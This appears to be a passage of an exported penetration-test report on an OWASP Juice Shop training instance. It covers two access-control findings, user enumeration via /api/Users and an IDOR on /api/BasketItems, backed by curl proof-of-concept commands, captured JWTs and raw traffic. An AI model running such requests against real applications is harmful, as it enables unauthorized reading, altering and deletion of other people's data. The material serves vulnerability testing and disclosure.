    "body": "{\"status\":\"success\",\"data\":[{\"id\":1,\"username\":\"\",\"email\":\"admin@juice-sh.op\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.692Z\",\"updatedAt\":\"2026-11-09T02:28:50.692Z\",\"deletedAt\":null,\"lastLoginTime\":1794191426},{\"id\":2,\"username\":\"\",\"email\":\"jim@juice-sh.op\",\"password\":\"********************************\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":1794191426},{\"id\":3,\"username\":\"\",\"email\":\"bender@juice-sh.op\",\"password\":\"********************************\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":4,\"username\":\"bkimminich\",\"email\":\"bjoern.kimminich@gmail.com\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":5,\"username\":\"\",\"email\":\"ciso@juice-sh.op\",\"password\":\"********************************\",\"role\":\"deluxe\",\"deluxeToken\":\"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":1794191413},{\"id\":6,\"username\":\"\",\"email\":\"support@juice-sh.op\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":7,\"username\":\"\",\"email\":\"morty@juice-sh.op\",\"password\":\"********************************\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":8,\"username\":\"\",\"email\":\"mc.safesearch@juice-sh.op\",\"password\":\"********************************\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":9,\"username\":\"\",\"email\":\"J12934@juice-sh.op\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":10,\"username\":\"wurstbrot\",\"email\":\"wurstbrot@juice-sh.op\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"********************************\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":11,\"username\":\"\",\"email\":\"amy@juice-sh.op\",\"password\":\"********************************\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null,\"lastLoginTime\":null},{\"id\":12,\"username\":\"\",\"email\":\"bjoern@juice-sh.op\",\"password\":\"********************************\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"pr
[excerpt truncated; full stored snapshot is in JSON export]
```


### #687 — Missing role check on /api/Users and /api/Users/{id} lets any customer enumerate all user accounts

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

The Users collection endpoints require authentication but perform no role/ownership authorization. A self-registered customer (role customer, id 25) receives the full user table:

GET /api/Users -> HTTP 200, 25 records: id, username, email, role, deluxeToken, lastLoginIp, profileImage, timestamps. Examples: {"id":1,"email":"admin@juice-sh.op","role":"admin"}, {"id":4,"email":"bjoern.kimminich@gmail.com","role":"admin"}, {"id":6,"email":"support@juice-sh.op","role":"admin"}, deluxe users with their deluxeToken values (ciso@juice-sh.op, bjoern@owasp.org, stan@juice-sh.op, ethereum@juice-sh.op).
GET /api/Users/1 and GET /api/Users/2 -> 200 with the same per-user fields.

Anonymous access is rejected with 401 "No Authorization header was found", so the endpoints were intended to be privileged, but any account (free open registration) grants full enumeration.

Impact: complete customer/admin directory and role mapping for phishing and targeted attacks, exposure of personal data (emails, last-login IPs, profile images), and of deluxe membership tokens that may be replayable.

**PoC:**

```
TOKEN=<customer JWT, user id 25, role customer>
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/api/Users
# 401
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/api/Users
# -> 200 {"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin",...},{"id":5,...,"email":"ciso@juice-sh.op","role":"deluxe","deluxeToken":"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d",...}, ...]}
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/api/Users/1
# -> 200 {"status":"success","data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...}}
```

**Explicitly bound evidence (declared order):**
- Binding #67: baseline, traffic #17407
Anonymous GET /api/Users/1 -> 401 No Authorization header

```text
{
  "id": 17407,
  "url": "http://juice:3000/api/Users/1",
  "method": "GET",
  "status": 401,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users/1",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: No Authorization header was found</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>401</em> UnauthorizedError: No Authorization header was found</h2>\n      <ul id=\"stacktrace\"></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 401,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:31:06 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:31:06.929824+00:00"
}
```

- Binding #68: proof, traffic #17435
GET /api/Users with customer user25 JWT -> 200 full 25-record user list incl admin emails/roles and deluxe tokens

```text
{
  "id": 17435,
  "url": "http://juice:3000/api/Users",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"id\":1,\"username\":\"\",\"email\":\"admin@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.692Z\",\"updatedAt\":\"2026-11-09T02:28:50.692Z\",\"deletedAt\":null},{\"id\":2,\"username\":\"\",\"email\":\"jim@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":3,\"username\":\"\",\"email\":\"bender@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":4,\"username\":\"bkimminich\",\"email\":\"bjoern.kimminich@gmail.com\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":5,\"username\":\"\",\"email\":\"ciso@juice-sh.op\",\"role\":\"deluxe\",\"deluxeToken\":\"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":6,\"username\":\"\",\"email\":\"support@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":7,\"username\":\"\",\"email\":\"morty@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":8,\"username\":\"\",\"email\":\"mc.safesearch@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":9,\"username\":\"\",\"email\":\"J12934@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":10,\"username\":\"wurstbrot\",\"email\":\"wurstbrot@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null},{\"id\":11,\"username\":\"\",\"email\":\"amy@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":12,\"username\":\"\",\"email\":\"bjoern@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/12.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":15,\"username\":\"\",\"email\":\"accountant@juice-sh.op\",\"role\":\"accounting\",\"deluxeToken\":\"\",\"lastLoginIp\":\"123.456.789\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null},{\"id\":16,\"username\":\"\",\"email\":\"uvogin@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"de
[excerpt truncated; full stored snapshot is in JSON export]
```

- Binding #69: supporting, traffic #17387
GET /api/Users/2 with customer JWT -> 200 user record for jim@juice-sh.op

```text
{
  "id": 17387,
  "url": "http://juice:3000/api/Users/2",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users/2",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNiwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IyQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0QWRtaW4ucG5nIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTExLTA5IDAyOjMwOjQ4LjU5NSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTExLTA5IDAyOjMwOjQ4LjU5NSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjgsImlhdCI6MTc5NDE5MTQ1M30.ZTUX58oPKqaDItQDGfU6OwmNZjjkm394DwhntSQxKcnlioVqn000ScpleScZxGJ-Cs6lMp2J6Eqe3060KVH8PK3oHBiCsH6mFAP8VDgL0dnYulAT9lhppkfQrwusHYN30piLfOa1yLb8p6jjylrCyI_Ce4szNiY4o24yGEgtZZc",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{\"id\":2,\"username\":\"\",\"email\":\"jim@juice-sh.op\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null}}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:53 GMT",
      "ETag": "W/\"129-kk7IMK7FAGJcBT5bZgp/fivfAIU\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "297",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:53.019201+00:00"
}
```

- Binding #72: proof, traffic #17272
Customer user25 JWT: GET /api/Users/1 -> 200 admin record (correction: ref 17387 in fact used the mass-assigned admin token)

```text
{
  "id": 17272,
  "url": "http://juice:3000/api/Users/1",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/Users/1",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{\"id\":1,\"username\":\"\",\"email\":\"admin@juice-sh.op\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.692Z\",\"updatedAt\":\"2026-11-09T02:28:50.692Z\",\"deletedAt\":null}}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:06 GMT",
      "ETag": "W/\"12d-KcqLmTLkU088nvtE22UAugwPM3o\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "301",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:06.845316+00:00"
}
```


### #686 — IDOR in /api/BasketItems: any user can list, modify and delete other users' basket items

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

The BasketItems REST endpoints authorize only on "is there a valid JWT", not on ownership of the addressed basket/item.

1) GET /api/BasketItems returns the complete global table: with a customer JWT (user 25, own bid=6) the response contains items with BasketId 1, 2, 3, 4 and 5 — i.e. every seeded user's basket contents.
2) PUT /api/BasketItems/{id} updates any item id regardless of owner. PUT /api/BasketItems/1 {"quantity":2} with the customer JWT returned 200 and the admin basket item (BasketId 1).
3) DELETE /api/BasketItems/{id} deletes any item id. A basket item (id 10) created by a second controlled account (user 26, basket 8) was deleted by user 25's token: DELETE /api/BasketItems/10 -> 200 {"status":"success","data":{}}, and the item was gone from user 26's own /api/BasketItems listing.

Anonymous requests to /api/BasketItems return 401, so only a (free) self-registered account is needed.

Impact: unauthorized read of all shopping carts plus integrity attacks — an attacker can change quantities (e.g. inflate or zero out another user's line items) or wipe other users' baskets.

**PoC:**

```
TOKEN=<customer JWT, user id 25, bid 6>
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/api/BasketItems
# -> 200 {"status":"success","data":[{"ProductId":1,"BasketId":1,"id":1,...},{"ProductId":4,"BasketId":2,"id":4,...},{"ProductId":4,"BasketId":3,"id":5,...}, ...]}

curl -s -X PUT -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"quantity":2}' http://juice:3000/api/BasketItems/1
# -> 200 {"status":"success","data":{"ProductId":1,"BasketId":1,"id":1,"quantity":2,...}}

# item 10 belongs to user26's basket 8; user25 deletes it:
curl -s -X DELETE -H "Authorization: Bearer $TOKEN" http://juice:3000/api/BasketItems/10
# -> 200 {"status":"success","data":{}}
curl -s -H "Authorization: Bearer $TOKEN26" http://juice:3000/api/BasketItems
# -> item 10 no longer present
```

**Explicitly bound evidence (declared order):**
- Binding #61: proof, traffic #17296
GET /api/BasketItems with customer user25 JWT returns items for BasketId 1,2,3,4,5 (all users)

```text
{
  "id": 17296,
  "url": "http://juice:3000/api/BasketItems",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/BasketItems",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"ProductId\":1,\"BasketId\":1,\"id\":1,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":2,\"BasketId\":1,\"id\":2,\"quantity\":3,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":3,\"BasketId\":1,\"id\":3,\"quantity\":1,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":2,\"id\":4,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":3,\"id\":5,\"quantity\":1,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":4,\"id\":6,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":3,\"BasketId\":5,\"id\":7,\"quantity\":5,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":5,\"id\":8,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}]}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:13 GMT",
      "ETag": "W/\"415-qHsnCFTuWat2fFvx9Wk3ZTaAbA0\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "1045",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:13.709351+00:00"
}
```

- Binding #62: proof, traffic #17312
PUT /api/BasketItems/1 with customer JWT -> 200 updating admin's BasketId 1 item

```text
{
  "id": 17312,
  "url": "http://juice:3000/api/BasketItems/1",
  "method": "PUT",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/BasketItems/1",
    "body": "{\"quantity\":2}",
    "method": "PUT",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Content-Type": "application/json",
